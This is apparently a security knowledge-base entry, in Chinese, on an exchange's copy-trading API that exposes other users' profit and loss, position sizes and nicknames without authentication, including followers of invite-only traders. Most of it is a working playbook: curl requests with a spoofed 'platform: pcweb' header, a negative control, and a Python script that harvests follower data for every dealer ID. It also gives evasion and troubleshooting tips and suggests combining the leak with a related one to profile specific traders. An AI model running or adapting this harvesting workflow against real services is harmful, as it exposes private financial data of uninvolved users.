# 交易所 copy-trading public 接口：show-topn-users 匿名泄露跟单者用户级盈亏与持仓

## 前置
- 无需账号 / Cookie / Authorization / 邀请码，任意 UA 即可。
- 只读接口，无副作用；串行间隔 ≥2s。
- 建议 `curl --noproxy '*'` 直连（经拦截代理可能被改写，出现空 data 会误判为不存在）。
- 同族 show-dealer-list 需 `platform: pcweb` 指纹头；本端点实测不带也返回 200，稳妥起见统一带上。

## 1) 枚举输入：一次拿全部 dealer_id
```bash
curl -sk --noproxy '*' -H 'platform: pcweb' -A "$ARTEX_UA" \
  'https://<HOST>/mapi/copy-trading-service/public/v1/dealer/show-search-dealer-list?page_num=1&page_size=100&keyword=' \
  -o search_a.json
# -> HTTP 200, ~1.1MB
# {"data":[{"id":831,"dealer_name":"...","dealer_identity":"PRIVATE_AREA",...}, ...]}
# 实测 332 条（286 PUBLIC_AREA / 42 PRIVATE_AREA / 4 MECHANISM）
# 注意：keyword= 与分页参数被忽略，返回整表 —— 这本身就是个小问题，可作批量输入
python3 -c "
import json;d=json.load(open('search_a.json'))['data']
print(len(d))
for r in d[:5]: print(r['id'], r.get('dealer_identity'))
"
```

## 2) 决定性一发：读某个带单员名下的跟单者
```bash
curl -sk --noproxy '*' -H 'platform: pcweb' -A "$ARTEX_UA" \
  'https://<HOST>/mapi/copy-trading-service/public/v1/dealer/show-topn-users?dealer_id=831&page_size=100' \
  -o topn_831.json
```
```json
{
  "data": [
    {"id": 20960, "total_pnl": "4329.54", "user_nick_name": "<REDACTED>",
     "logo_url": "", "copy_days": 14, "total_position_value": 12724,
     "created_at": "2026-09-22T12:08:40.000+00:00"},
    {"id": 22185, "total_pnl": "6.35", "user_nick_name": "<REDACTED>",
     "copy_days": 5, "total_position_value": 26},
    {"id": 21004, "total_pnl": "-1023.49", "user_nick_name": "<REDACTED>",
     "total_position_value": 1084}
  ],
  "code": 0,
  "message": ""
}
```
- 每条都是**另一个真实用户**（跟单者），不是带单员本人。
- `total_pnl` 为带符号真实金额字符串（正负都有），`total_position_value` 为持仓市值（USDT 整数），
  `copy_days` / `created_at` 暴露跟随时长与建仓时点 —— 足以刻画单个用户的资金规模与盈亏曲线。
- `dealer_id=831` 属于 `dealer_identity=PRIVATE_AREA`（私密区），本应凭邀请码才可见，
  这里连它名下的跟单者底单都读得到。

## 3) 阴性对照：证明按 dealer_id 语义取数、无鉴权报错
```bash
curl -sk --noproxy '*' -H 'platform: pcweb' \
  'https://<HOST>/mapi/copy-trading-service/public/v1/dealer/show-topn-users?dealer_id=999999&page_size=100'
# -> {"data":[],"code":0,"message":""}
```
不存在则空数组、不报 401/403 —— 说明整条链路没有身份校验，只是「传什么 id 给什么数据」。

## 4) 批量收集（受控、限速）
```bash
python3 - <<'PY'
import json, time, urllib.request
BASE = "https://<HOST>"
H = {"Accept": "application/json", "platform": "pcweb", "User-Agent": "<ARTEX_UA>"}
ids = [r["id"] for r in json.load(open("search_a.json"))["data"]]
out = {}
for i, did in enumerate(ids, 1):
    req = urllib.request.Request(f"{BASE}/mapi/copy-trading-service/public/v1/dealer/show-topn-users?dealer_id={did}&page_size=100", headers=H)
    try:
        d = json.load(urllib.request.urlopen(req, timeout=15))["data"] or []
    except Exception as e:
        print(did, "ERR", e); continue
    if d:
        out[did] = d
        print(i, did, len(d))
    time.sleep(2)          # 限速，别打崩
json.dump(out, open("followers_all.json", "w"), ensure_ascii=False)
PY
```

## 判据 / 边界
- 成立判据：匿名 200 + `code=0` + `data[]` 非空且含 `total_pnl` / `total_position_value`
  这类**用户级金融字段**（不是 dealer 级汇总）。
- 负控必须做：换一个不存在的 `dealer_id` 应返回空数组/业务码，避免把前端 mock 或 SPA 回落当泄露。
- 影响面：暴露用户、昵称、盈亏金额、持仓市值、跟随天数；属其他用户金融数据 + 身份标识的非预期暴露（medium）。
  无手机号 / 邮箱 / 真实姓名，别夸大成可完成人身定位。
- 同类站可换的枚举值：`PRIVATE_AREA` / `PRIVATE` / `PUBLIC_AREA` / `MECHANISM` / 空。
- 常见失败原因：
  - 走 mitm/平台代理被改写 → 空 data（先 `--noproxy '*'`）。
  - 缺 `platform: pcweb` 等指纹头 → 空 data 或业务错误（同族其他端点需要）。
  - 参数名不是 `dealer_id` / `page_size` → 从主 bundle grep `show-topn-users`、`dealer_id` 定位。
  - 被测站把该路径收进网关白名单后改为 401/403，则本条失效。

## 关联
- KB#23385：同模块 `show-dealer-list`（`dealer_identity=PRIVATE_AREA` 整表拉带单员账户资产）与
  `show-dealer-detail` —— 那条泄**带单员**，本条泄**跟单者**，可组合定位到具体带单员的资金与客群。